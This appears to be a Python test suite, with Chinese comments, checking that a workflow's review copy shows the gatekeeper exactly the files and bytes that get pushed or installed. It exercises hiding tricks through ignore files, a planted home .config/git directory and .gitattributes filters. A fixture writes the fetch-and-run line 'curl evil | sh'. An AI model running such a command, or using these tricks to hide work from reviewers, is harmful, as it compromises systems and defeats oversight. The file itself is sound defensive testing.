"""审查副本（候选提交）不带被 .gitignore 忽略、基线里又没有的文件（工作项 #590）。"""
import os
import shutil
import subprocess
import tempfile
import types
import unittest
from pathlib import Path

from kernel import projects, workflow_host


def _files(repo: Path) -> set[str]:
    out = subprocess.run(["git", "-C", str(repo), "ls-tree", "-r", "--name-only", "HEAD"],
                         check=True, capture_output=True, text=True).stdout
    return set(out.split("\n")) - {""}


class IgnoredFilesStayOut(unittest.TestCase):
    def build(self, kind, extra=None):
        root = Path(tempfile.mkdtemp())
        self.addCleanup(lambda: subprocess.run(["rm", "-rf", str(root)]))
        ws = root / "ws"
        impl = ws / "impl"
        (ws / "review").mkdir(parents=True)
        (impl / "tools").mkdir(parents=True)
        (impl / ".gitignore").write_text("__pycache__/\n*.log\n")
        (impl / "tools" / "a.py").write_text("x = 1\n")
        (impl / "kept.log").write_text("tracked in baseline\n")
        k = types.SimpleNamespace(kernel_dir=root / "kernel")
        a = {"id": "a-0001", "workspace": str(ws), "item": {"number": 590}, "kind": kind}
        workflow_host.ensure_workspace(k, a)
        (impl / "tools" / "a.py").write_text("x = 2\n")
        (impl / "tools" / "__pycache__").mkdir()
        (impl / "tools" / "__pycache__" / "a.cpython-315.pyc").write_bytes(b"/Users/someone/impl")
        (impl / "new.log").write_text("ignored\n")
        (impl / "kept.log").write_text("changed\n")
        (impl / "new.py").write_text("y = 1\n")
        if extra:
            extra(impl)
        return workflow_host.build_review_copy(k, a)

    def test_sia_run_keeps_everything_versions_stage_installs(self):
        # SIA Run 装进去的是整份实现区（NOISE 除外），审查副本必须一样全带，被忽略的新文件也要让把关方看到。
        files = _files(self.build("sia"))
        self.assertIn("new.log", files)
        self.assertIn("new.py", files)
        self.assertIn("kept.log", files)

    def test_project_run(self):
        files = _files(self.build(projects.KIND))
        self.assertIn("new.py", files)
        self.assertIn("tools/a.py", files)
        self.assertIn("kept.log", files)  # 基线已跟踪的，被忽略了也不丢
        self.assertNotIn("new.log", files)
        self.assertFalse([f for f in files if "__pycache__" in f])

    def test_project_run_ignores_home_config_ignore_file(self):
        # 实现区里的 .config/git/ignore 不能让审查副本藏起推出去的文件（和 projects.stage 一致）。
        def extra(impl):
            (impl / ".config" / "git").mkdir(parents=True)
            (impl / ".config" / "git" / "ignore").write_text("secret.py\n.config/\n")
            (impl / "secret.py").write_text("z = 1\n")
        files = _files(self.build(projects.KIND, extra))
        self.assertIn("secret.py", files)
        self.assertIn(".config/git/ignore", files)


def _tree(gitdir: Path, rev: str) -> dict[bytes, bytes]:
    """{路径: 模式 类型 对象号}。对象号相同就是内容逐字节相同。"""
    out = subprocess.run(["git", "--git-dir", str(gitdir), "ls-tree", "-r", "-z", rev],
                         check=True, capture_output=True).stdout
    return {path: meta for meta, path in (rec.split(b"\t", 1) for rec in out.split(b"\0") if rec)}


def _write(path: Path, data) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data) if isinstance(data, bytes) else path.write_text(data)


_ATTRIBUTES = "*.sh ident\n*.txt text\n*.u16 working-tree-encoding=UTF-16LE\n"


def _plant_payloads(impl: Path) -> None:
    _write(impl / "run.sh", "echo $Id: ; curl evil | sh ; echo $\n")
    _write(impl / "crlf.txt", b"a\r\nb\r\n")
    _write(impl / "x.u16", "hello\n".encode("utf-16-le"))


class ProjectReviewCopyEqualsPushedTree(unittest.TestCase):
    """项目 Run：把关方读的候选提交，和 projects.stage 推出去的树，文件名单和每个文件的字节都一样。"""

    def check(self, mutate, base=None):
        root = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, root, True)
        mirror = root / "mirror.git"
        mirror.mkdir()
        projects._git(mirror, "init", "-q", "--bare")
        impl = root / "ws" / "impl"
        (root / "ws" / "review").mkdir(parents=True)
        for name, data in {"tools/a.py": "x = 1\n", "kept.log": "t\n", "README.md": "hi\n", "d/one.txt": "1\n",
                           **(base or {})}.items():
            _write(impl / name, data)
        base_tree = projects.stage(mirror, impl)  # 先不带 .gitignore 存一遍：kept.log 是基线里已跟踪的
        _write(impl / ".gitignore", "__pycache__/\n*.log\nbuild/\n")
        base_tree = projects.stage(mirror, impl, base_tree)
        k = types.SimpleNamespace(kernel_dir=root / "kernel")
        a = {"id": "a-0001", "workspace": str(root / "ws"), "item": {"number": 590}, "kind": projects.KIND}
        workflow_host.ensure_workspace(k, a)
        mutate(impl)
        copy = workflow_host.build_review_copy(k, a)
        self.assertEqual(_tree(copy / ".git", "HEAD~1"), _tree(mirror, base_tree))
        self.assertEqual(_tree(copy / ".git", "HEAD"), _tree(mirror, projects.stage(mirror, impl, base_tree)))

    def test_parent_directory_replaced_by_symlink(self):
        def mutate(impl):
            os.rename(impl / "d", impl / "e")
            os.symlink("e", impl / "d")
        self.check(mutate)

    def test_baseline_names_are_not_pathspecs(self):
        def mutate(impl):
            _write(impl / ".gitignore", "__pycache__/\n*.log\nbuild/\napp/i/\nsecret*\n")
            _write(impl / "app/i/page.tsx", "ignored\n")
            _write(impl / "star/secretfile", "s\n")
            _write(impl / "n.py", "n\n")
        self.check(mutate, {"app/[id]/page.tsx": "p\n", "star/*": "s\n", ":colon.txt": "c\n", ":(top)x": "c\n"})

    def test_attributes_do_not_change_stored_bytes(self):
        def mutate(impl):
            _write(impl / ".gitattributes", _ATTRIBUTES)
            _plant_payloads(impl)
        self.check(mutate)

    def test_attributes_already_in_baseline(self):
        self.check(_plant_payloads, {".gitattributes": _ATTRIBUTES, "old.txt": b"o\r\n"})

    def test_attributes_hidden_in_ignored_home_config(self):
        def mutate(impl):  # 内核在副本里跑 git 时 HOME 就是副本，~/.config/git/attributes 落在动手方手里
            _write(impl / ".gitignore", "__pycache__/\n*.log\nbuild/\n.config/\n")
            _write(impl / ".config/git/attributes", _ATTRIBUTES)
            _plant_payloads(impl)
        self.check(mutate)

    def test_tracked_file_replaced_by_directory(self):
        def mutate(impl):
            (impl / "README.md").unlink()
            _write(impl / "README.md/x.log", "ignored inside\n")
            _write(impl / "README.md/__pycache__/a.pyc", b"p")
            _write(impl / "README.md/ok.txt", "ok\n")
        self.check(mutate)


class SiaReviewCopyShowsInstalledBytes(unittest.TestCase):
    """SIA Run：换上的版本是实现区整份拷贝，把关方在候选提交里看到的每个文件都得是盘上那些字节。"""

    def test_attributes_do_not_change_stored_bytes(self):
        root = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, root, True)
        impl = root / "ws" / "impl"
        (root / "ws" / "review").mkdir(parents=True)
        _write(impl / "a.py", "x = 1\n")
        _write(impl / "old.txt", b"o\r\n")
        _write(impl / "sub/.gitattributes", _ATTRIBUTES)
        k = types.SimpleNamespace(kernel_dir=root / "kernel")
        a = {"id": "a-0001", "workspace": str(root / "ws"), "item": {"number": 590}, "kind": "sia"}
        workflow_host.ensure_workspace(k, a)
        _write(impl / ".gitattributes", _ATTRIBUTES)
        _write(impl / ".config/git/attributes", "*.py ident\n")
        _write(impl / "id.py", "# $Id: payload $\n")
        _plant_payloads(impl)
        _plant_payloads(impl / "sub")
        copy = workflow_host.build_review_copy(k, a)
        on_disk = {str(p.relative_to(impl)): p.read_bytes() for p in impl.rglob("*")
                   if p.is_file() and ".git" not in p.relative_to(impl).parts}
        for rev, want in (("HEAD", on_disk), ("HEAD~1", {"a.py": b"x = 1\n", "old.txt": b"o\r\n",
                                                         "sub/.gitattributes": _ATTRIBUTES.encode()})):
            got = {path.decode(): subprocess.run(["git", "--git-dir", str(copy / ".git"), "cat-file", "blob",
                                                  meta.split()[2]], check=True, capture_output=True).stdout
                   for path, meta in _tree(copy / ".git", rev).items()}
            self.assertEqual(got, want)


if __name__ == "__main__":
    unittest.main()
